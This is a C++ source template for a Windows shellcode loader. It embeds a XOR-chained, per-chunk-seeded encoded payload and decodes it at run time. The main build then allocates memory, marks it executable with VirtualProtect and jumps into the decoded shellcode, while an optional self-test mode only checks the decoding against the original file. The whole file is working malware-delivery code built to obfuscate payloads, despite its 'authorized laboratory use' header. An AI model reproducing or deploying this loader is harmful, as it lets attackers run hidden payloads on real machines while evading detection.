// Authorized security laboratory use only. chainxor v2 decoder.
// Format contract: src/chainxor.rs — 24-byte header, then per 256-byte chunk a
// u32 seed and the encoded chunk. Portable C++: no arch-specific asm, so the same
// template builds with i686-w64-mingw32-g++, x86_64-w64-mingw32-g++ or MSVC.
//
// With -DCHAINXOR_SELFTEST it only decodes and compares against the original file
// given as argv[1]: no Windows API and the payload is never executed. That is the
// differential check against the Rust encoder, runnable on any host.

#include <cstddef>
#include <cstdint>
#include <cstring>

namespace {

constexpr std::size_t kRealLen = {{ real_len }};
constexpr unsigned char kBlob[] = { {{ data }} };

struct XorShift64Star {
    std::uint64_t state;
    std::uint64_t next() {
        state ^= state >> 12;
        state ^= state << 25;
        state ^= state >> 27;
        return state * 0x2545F4914F6CDD1DULL;
    }
};

std::uint64_t load64(const unsigned char* p) {
    std::uint64_t value = 0;
    for (int i = 0; i < 8; ++i) value |= std::uint64_t(p[i]) << (8 * i);
    return value;
}

std::uint32_t load32(const unsigned char* p) {
    std::uint32_t value = 0;
    for (int i = 0; i < 4; ++i) value |= std::uint32_t(p[i]) << (8 * i);
    return value;
}

// Writes padded_len decoded bytes to `out`. False on any malformed length, version or seed.
bool decode_chainxor_v2(unsigned char* out) {
    constexpr std::size_t kHeader = 24;
    constexpr std::size_t kChunk = 256;
    const std::size_t blob_len = sizeof(kBlob);
    if (blob_len < kHeader) return false;
    const std::uint64_t seed = load64(kBlob + 16);
    if (seed == 0) return false;
    if ((load64(kBlob + 8) ^ seed) != 2) return false;
    const std::uint64_t real_len = load64(kBlob) ^ seed;
    if (real_len != kRealLen) return false;
    const std::size_t padded = (std::size_t(real_len) + 7) & ~std::size_t(7);
    const std::size_t chunks = (padded + kChunk - 1) / kChunk;
    if (blob_len != kHeader + chunks * 4 + padded) return false;

    const unsigned char* cursor = kBlob + kHeader;
    for (std::size_t c = 0; c < chunks; ++c) {
        const std::uint32_t chunk_seed = load32(cursor);
        cursor += 4;
        if (chunk_seed == 0) return false;
        const std::size_t left = padded - c * kChunk;
        const std::size_t len = left < kChunk ? left : kChunk;
        XorShift64Star prng{chunk_seed};
        unsigned char prev = static_cast<unsigned char>(chunk_seed & 0xff);
        std::uint64_t key = 0;
        for (std::size_t i = 0; i < len; ++i) {
            if (i % 8 == 0) key = prng.next();
            const unsigned char cipher = cursor[i];
            out[i] = cipher ^ static_cast<unsigned char>((key >> (8 * (i % 8))) & 0xff) ^ prev;
            prev = cipher;
        }
        out += len;
        cursor += len;
    }
    return true;
}

}  // namespace

#ifdef CHAINXOR_SELFTEST

#include <cstdio>
#include <cstdlib>

// Decodes into a plain heap buffer and compares with the original shellcode file.
int main(int argc, char** argv) {
    if (argc != 2) return 2;
    const std::size_t padded = (kRealLen + 7) & ~std::size_t(7);
    auto* expected = static_cast<unsigned char*>(std::malloc(kRealLen));
    auto* out = static_cast<unsigned char*>(std::malloc(padded));
    if (expected == nullptr || out == nullptr) return 2;
    std::FILE* file = std::fopen(argv[1], "rb");
    if (file == nullptr) return 2;
    const std::size_t read = std::fread(expected, 1, kRealLen, file);
    // Exactly kRealLen bytes, not a prefix: one more byte in the file is a failure too.
    const bool whole_file = read == kRealLen && std::fgetc(file) == EOF;
    std::fclose(file);
    const bool ok = whole_file && decode_chainxor_v2(out)
        && std::memcmp(out, expected, kRealLen) == 0;
    std::printf(ok ? "chainxor selftest: ok\n" : "chainxor selftest: mismatch\n");
    std::free(expected);
    std::free(out);
    return ok ? 0 : 1;
}

#else

#include <windows.h>

int main() {
    const std::size_t padded = (kRealLen + 7) & ~std::size_t(7);
    void* memory = VirtualAlloc(nullptr, padded, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (memory == nullptr) return 1;
    auto* buffer = static_cast<unsigned char*>(memory);
    if (!decode_chainxor_v2(buffer)) {
        VirtualFree(memory, 0, MEM_RELEASE);
        return 2;
    }
    // No RWX window: the page is writable only while it is being decoded.
    DWORD old_protect = 0;
    if (!VirtualProtect(memory, padded, PAGE_EXECUTE_READ, &old_protect)) {
        VirtualFree(memory, 0, MEM_RELEASE);
        return 3;
    }
    FlushInstructionCache(GetCurrentProcess(), memory, padded);
    using EntryPoint = void (*)();
    reinterpret_cast<EntryPoint>(buffer)();
    return 0;
}

#endif
